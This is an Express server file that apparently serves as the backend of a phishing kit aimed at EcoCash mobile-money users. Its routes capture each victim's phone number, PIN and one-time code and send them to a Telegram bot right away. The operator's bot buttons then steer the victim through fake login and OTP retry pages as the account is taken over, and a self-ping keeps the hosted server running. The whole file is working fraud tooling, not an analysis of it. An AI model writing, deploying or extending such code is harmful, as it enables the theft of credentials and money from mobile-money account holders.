require('dotenv').config();
const express = require('express');
const path = require('path');
const db = require('./memory-db');
const tg = require('./telegram');

const app = express();
const PORT = 3000;

app.use(express.json());
app.use(express.urlencoded({ extended: true }));
app.use(express.static(path.join(__dirname, 'public')));

// --- ROUTES ---

app.post('/api/select-package', async (req, res) => {
    const { packageName, price } = req.body;
    const requestId = db.createSession(packageName, price);

    // 1. Respond to frontend immediately
    res.json({ requestId });

    // 2. Send Telegram message in background
    tg.sendMessage(`📦 *Package Selected*\n\nUser is moving to Login page.\n\n*Package:* ${packageName}\n*Price:* ${price}`)
      .catch(err => console.error("Telegram send error:", err));
});

app.post('/api/submit-login', async (req, res) => {
    const { requestId, phone, pin } = req.body;
    if (!db.getSession(requestId)) return res.status(400).json({ error: "Invalid session" });

    db.updateSession(requestId, { page: 2, phone, pin, status: 'pending', action: 'none' });
    
    const session = db.getSession(requestId);
    const baseText = `🔐 *New EcoCash Login Attempt*\n\n📱 *Phone:* ${phone}\n🔑 *PIN:* ${pin}\n📦 *Package:* ${session.packageName}`;
    db.updateSession(requestId, { baseText: baseText });

    const keyboard = {
        inline_keyboard: [[
            { text: "✅ Approve", callback_data: `approve_login:${requestId}` },
            { text: "❌ Reject", callback_data: `reject_login:${requestId}` }
        ]]
    };

    const msgId = await tg.sendMessage(`${baseText}\n\nDo you approve this login?`, keyboard);
    if (msgId) db.updateSession(requestId, { messageId: msgId });

    res.json({ success: true });
});

app.post('/api/submit-otp', async (req, res) => {
    const { requestId, otp } = req.body;
    if (!db.getSession(requestId)) return res.status(400).json({ error: "Invalid session" });

    db.updateSession(requestId, { page: 3, otp, status: 'pending', action: 'none' });

    const session = db.getSession(requestId);
    const baseText = `🔐 *EcoCash OTP Entered*\n\n📱 *Phone:* ${session.phone}\n🔑 *PIN:* ${session.pin}\n🔢 *OTP:* ${otp}\n📦 *Package:* ${session.packageName}`;
    db.updateSession(requestId, { baseText: baseText });

    const keyboard = {
        inline_keyboard: [
            [{ text: "✅ Correct PIN & OTP", callback_data: `otp_success:${requestId}` }],
            [{ text: "❌ Wrong PIN (Retry Login)", callback_data: `otp_wrong_pin:${requestId}` }],
            [{ text: "🔄 Wrong OTP (Retry OTP)", callback_data: `otp_wrong_otp:${requestId}` }]
        ]
    };

    if (session.messageId) {
         await tg.editMessage(session.messageId, `${session.baseText}\n\n_Processed._`);
    }
    
    const msgId = await tg.sendMessage(`${baseText}\n\nSelect the outcome:`, keyboard);
    if (msgId) db.updateSession(requestId, { messageId: msgId });

    res.json({ success: true });
});

app.get('/api/check-status/:requestId', (req, res) => {
    const session = db.getSession(req.params.requestId);
    if (!session) return res.status(404).json({ error: "Not found" });
    res.json({ page: session.page, status: session.status, action: session.action, phone: session.phone, pin: session.pin, otp: session.otp });
});

app.post('/api/clear-action', (req, res) => {
    db.clearAction(req.body.requestId);
    res.json({ success: true });
});

// --- TELEGRAM POLLING LOOP ---
let lastUpdateId = 0;

async function poll() {
    try {
        const updates = await tg.getUpdates(lastUpdateId + 1);

        for (const update of updates) {
            lastUpdateId = update.update_id;
            if (!update.callback_query) continue;

            const cb = update.callback_query;
            const [action, requestId] = cb.data.split(':');
            const session = db.getSession(requestId);

            if (!session) continue;

            await tg.answerCallback(cb.id, "Action recorded!");

            let newStatusText = "";

            if (action === 'approve_login') {
                db.updateSession(requestId, { page: 3, status: 'approved', action: 'go_to_page3' });
                newStatusText = `✅ *LOGIN APPROVED*\n_Waiting for user to enter OTP..._`;
            } 
            else if (action === 'reject_login') {
                db.updateSession(requestId, { status: 'rejected', action: 'go_to_page2' });
                newStatusText = `❌ *LOGIN REJECTED*`;
            }
            else if (action === 'otp_success') {
                db.updateSession(requestId, { action: 'success' });
                newStatusText = `🎉 *LOGIN FULLY APPROVED*\n_Access Granted._`;
            }
            else if (action === 'otp_wrong_pin') {
                db.updateSession(requestId, { page: 2, status: 'pending', action: 'go_to_page2' });
                newStatusText = `❌ *WRONG PIN*\n_Sent back to Login page._`;
            }
            else if (action === 'otp_wrong_otp') {
                db.updateSession(requestId, { page: 3, status: 'pending', action: 'retry_otp' });
                newStatusText = `🔄 *WRONG OTP*\n_Asking user to retry._`;
            }

            if (session.baseText && newStatusText) {
                const finalText = `${session.baseText}\n\n➡️ ${newStatusText}`;
                await tg.editMessage(cb.message.message_id, finalText);
            }
        }
    } catch (error) {
        console.error("Polling Error:", error.message);
        if (error.message.includes('409') || error.message.includes('404')) {
            process.exit(1);
        }
    } finally {
        setTimeout(poll, 2000);
    }
}

// --- SELF-PING / KEEP-ALIVE ---
const SELF_URL = process.env.RENDER_EXTERNAL_URL || process.env.SELF_PING_URL;

if (SELF_URL) {
  setInterval(async () => {
    try {
      const res = await fetch(SELF_URL);
      console.log(`⏰ Self-ping to ${SELF_URL} → Status: ${res.status}`);
    } catch (e) {
      console.error(`⚠️ Self-ping failed: ${e.message}`);
    }
  }, 600000); // 10 minutes
  console.log(`🔄 Self-pinger activated for: ${SELF_URL}`);
} else {
  console.log(`ℹ️ SELF_URL not set. Self-pinger disabled (local mode).`);
}

app.listen(PORT, async () => {
    console.log(`\n✅ Server running at http://localhost:${PORT}`);
    await tg.deleteWebhook();
    console.log(`🤖 Telegram Bot Connected...`);
    poll();
});